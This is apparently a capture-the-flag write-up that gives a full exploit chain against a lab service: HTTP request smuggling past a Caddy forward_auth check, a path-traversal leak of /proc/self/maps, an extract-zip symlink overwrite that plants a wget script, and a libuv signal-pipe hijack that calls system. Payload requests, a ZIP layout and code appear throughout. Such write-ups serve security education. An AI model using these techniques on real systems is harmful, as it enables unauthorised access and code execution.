# Wings

Caddy listens on port 8080. Requests under `/media/*` pass through Apache Traffic Server (ATS) to Lwan's file server. Caddy adds an internal Basic credential to those requests. For every other path, Caddy asks Lwan for `/backstage/index.html` through `forward_auth` before sending the original request to Showrunner. That page requires a different Basic credential. The container generates both passwords at startup; the source bundle contains neither. Port 8080 is the only published port.

## Get through the authorization check

In the pinned Lwan source, GET lacks the method flag that makes `prepare_for_response()` read a request body. Caddy and ATS forward a GET's declared body, while Lwan responds as soon as it parses the headers. It then treats the body bytes as the start of another request. ATS is configured to return idle Lwan sockets to its `global_locked` origin pool. Its documented `auth_server_session_private: 2` setting allows a connection carrying an ordinary `Authorization` header to return to that pool.

Send this as one request to the public media route. Its 58-byte body starts a POST to Lwan's receipt endpoint. The POST declares one byte of body data but supplies none.

```http
GET /media/index.html HTTP/1.1
Host: TARGET
Content-Length: 58

POST /receipt HTTP/1.1
Host: local
Content-Length: 1

```

Use CRLF line endings. The outer request gets the ordinary `/index.html` response. Lwan's Lua route module opts into its built-in body reader, which leaves the inner POST waiting for exactly one byte.

The next protected request causes Caddy to ask for `/backstage/index.html`. ATS reuses the waiting Lwan socket, and the `G` at the start of Caddy's `GET` becomes the missing POST body byte. The receipt handler returns 200 and closes its connection. The first `/index.html` response already satisfied the media request; this second response arrives during the authorization exchange. ATS assigns it to Caddy's authorization check. Caddy accepts the 200 and sends the original request to Showrunner. Without the preceding media request, the check returns 401.

Closing the receipt connection matters. If the inner POST includes its body byte from the start, Lwan responds and closes before a later authorization check can use that socket. A complete inner GET to the file server fails because it lacks Caddy's media credential. Caddy sends that credential on media requests only, so an unfinished inner GET cannot pick it up from the later authorization check either.

ATS permits one concurrent connection from Caddy, and Caddy keeps its media connection idle for 100 ms after the response. A protected request sent immediately after a complete inner POST cannot use that connection. Once the idle interval ends, the complete POST's Lwan connection has closed, while the one-byte-short POST is still waiting. Wait about 150 ms after the media response before making the protected request. If the gateway returns 401 or 502, prime the media route again and retry.

Caddy's auth check is a separate GET, so it does not consume the original request body. That matters for the history ZIP uploads. Caddy's two reverse-proxy handlers have separate connection pools; ATS is the shared pool that lets the public request affect the later auth check. No parser or library source is modified for this stage.

## Work inside Showrunner

Showrunner imports and exports show history as ZIP files in the same Node process. Multer holds each uploaded ZIP in memory while `extract-zip` expands it. The export route later passes photo filenames from imported history to `archiver`. Prime the media route before every protected request below, including the export made during the spray.

The live image uses Showrunner 1.0.48, Node 24 on Alpine x86-64, and `extract-zip` 2.0.1. The server runs as UID 1000. Its code and dependencies are owned by root. A separate root process in the container serves the flag on `127.0.0.1:8000`; `/flag` is mode 0700, so a file read by the Node process cannot reveal the flag directly.

## Read the process map

`POST /api/shows/import` accepts `history.json` from an uploaded ZIP. Its photo records are copied into the database, including the `filename` field. `GET /api/shows/export` later joins that filename to the photo directory and passes the result to `archiver.file`.

Import a ZIP with a single show and a photo whose filename is `../../../proc/self/maps`:

```json
[{"id":101,"started_at":"2026-09-29T12:00:00.000Z","photos":[{"filename":"../../../proc/self/maps","uploaded_at":"2026-09-29T12:01:00.000Z"}]}]
```

Download the history export and read the `/proc/self/maps` member inside it. The three `..` components climb out of the show's photo directory, and `archiver` reads the resulting path when the export runs. This gives the Node process's live map. Find the mapping for `/lib/ld-musl-x86_64.so.1` at file offset zero. In the pinned image, musl's `system` symbol is at base address plus `0x5cf02`. Calculate the address for each instance; PIE and ASLR remain enabled.

## Write a script through the ZIP extractor

The imported ZIP is extracted by `extract-zip` 2.0.1. It accepts a symlink with an absolute target. If a later member has the same name, the extractor opens that path as an ordinary file and follows the symlink. Put `history.json` containing `[]` first, then two members named `pivot.bin`: a symlink to `/data/r`, followed by a regular file containing this script:

```sh
#!/bin/sh
set -e
mkdir -p /data/photos/20260929-120000-1
wget -q -O /data/photos/20260929-120000-1/flag.txt http://127.0.0.1:8000/flag.txt
```

The `20260929-120000-1` folder belongs to the imported show above. The ZIP import writes `/data/r` but does not run it. The Node user can write under `/data`; the application files under `/app` belong to root.

## Prepare a fake signal handle

The pinned libuv build has a signal pipe in the Node process. Its write end is file descriptor 15 in the lab image; inspect `/proc/<node-pid>/fd` in a local build to confirm the descriptor. The pipe accepts a 16-byte message with a handle pointer and signal number. libuv follows that pointer and calls the handle's callback, so the next step is to put a usable handle in memory.

Build a fake `uv_signal_t` in an upload buffer. Its first bytes form the command `sh /data/r`; the callback pointer at offset 96 is the map-derived address of `system`; and the signal number at offset 104 is 12. Place copies at 64-byte intervals through a stored `spray.bin` ZIP member. Use 3,936,566 bytes of spray data, two 8,388,506-byte padding members, and 2,500 one-byte trailing members. The resulting ZIP is 20,971,500 bytes. Multer holds a 20 MiB allocation for the ZIP while extraction works through the trailing members. The trailing entries keep the import active long enough for a concurrent export to reveal the allocation. Splitting the padding keeps each extracted padding buffer smaller than the ZIP buffer.

Start that import in one HTTP connection. While it is still processing, request the history export again and read `/proc/self/maps`. Compare anonymous mappings before and during the upload. The ZIP buffer can occupy an exact 20 MiB mapping or merge with temporary extraction buffers. In the merged case, the mapping's lower edge moves while its upper edge stays fixed. Calculate `buffer_start = mapping_end - 20 * 1024 * 1024`. A working fake-handle address is `buffer_start + 2 * 1024 * 1024 + 256`; this skips the ZIP header and lands among the repeated handles. The concurrent map read is essential because the heap mapping changes under ASLR. If no unambiguous changed mapping appears, take another map and repeat the spray.

## Send the pipe message

Use the same duplicate-member ZIP technique again. This time the symlink target is `/proc/self/fd/15`, and the following regular member contains exactly:

```python
struct.pack('<Qi', fake_handle_address, 12) + b'\0' * 4
```

The extractor opens its own process's FD and writes those 16 bytes. libuv reads the message, checks the fake handle's signal number, and calls its callback. The callback is `system`; its first argument is the fake handle pointer, whose first bytes are the shell command. The script fetches the flag through the local HTTP service and saves it in the show's photo folder. Prime the media route once more, then fetch `/photos/1/flag.txt` from Showrunner.
